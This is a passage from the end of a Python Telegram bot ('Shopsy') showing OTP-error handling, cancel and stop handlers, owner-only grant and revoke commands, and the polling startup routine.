                        [InlineKeyboardButton("🔙 Back", callback_data="main_menu")],
                    ]),
                )
                return DELETE_OTP
        except Exception as e:
            await update.message.reply_text(
                f"❌ Error verifying OTP: {str(e)}",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="main_menu")]]),
            )
            return ConversationHandler.END
    
    # ============================================================
    # CANCEL
    # ============================================================
    
    async def cancel(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        await update.message.reply_text("❌ Operation cancelled.")
        context.user_data.clear()
        await self.show_main_menu(update, context)
        return ConversationHandler.END
    
    async def cancel_callback(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        await query.edit_message_text("❌ Operation cancelled.")
        context.user_data.clear()
        await self.show_main_menu(update, context)
        return ConversationHandler.END
    
    # ============================================================
    # STOP COMMAND
    # ============================================================
    
    async def stop_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = update.effective_user.id
        if user_id in self.running_tasks:
            self.running_tasks[user_id].cancel()
            del self.running_tasks[user_id]
            await update.message.reply_text("🛑 Stopped all running tasks.")
        else:
            await update.message.reply_text("ℹ️ No running tasks found.")
    
    # ============================================================
    # OWNER COMMANDS
    # ============================================================
    
    async def grant_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != OWNER_ID:
            await update.message.reply_text("❌ Only the owner can grant access.")
            return
        try:
            target_id = int(context.args[0])
        except:
            await update.message.reply_text("Usage: /grant <user_id>")
            return
        grant_access(target_id)
        await update.message.reply_text(f"✅ User {target_id} granted access.")
    
    async def revoke_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != OWNER_ID:
            await update.message.reply_text("❌ Only the owner can revoke access.")
            return
        try:
            target_id = int(context.args[0])
        except:
            await update.message.reply_text("Usage: /revoke <user_id>")
            return
        revoke_access(target_id)
        await update.message.reply_text(f"✅ User {target_id} revoked.")

# ============================================================
# MAIN
# ============================================================

def main():
    if not BOT_TOKEN:
        print("❌ BOT_TOKEN is not set. Please set your bot token.")
        sys.exit(1)
    
    bot = ShopsyBot(BOT_TOKEN)
    app = bot.build_app()
    
    print("=" * 56)
    print("  SHOPSY TELEGRAM BOT - COMPLETE")
    print("=" * 56)
    print(f"👤 Owner ID: {OWNER_ID}")
    print(f"📁 Data directory: {DATA_DIR}")
    print("=" * 56)
    print("Bot is running...")
    
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()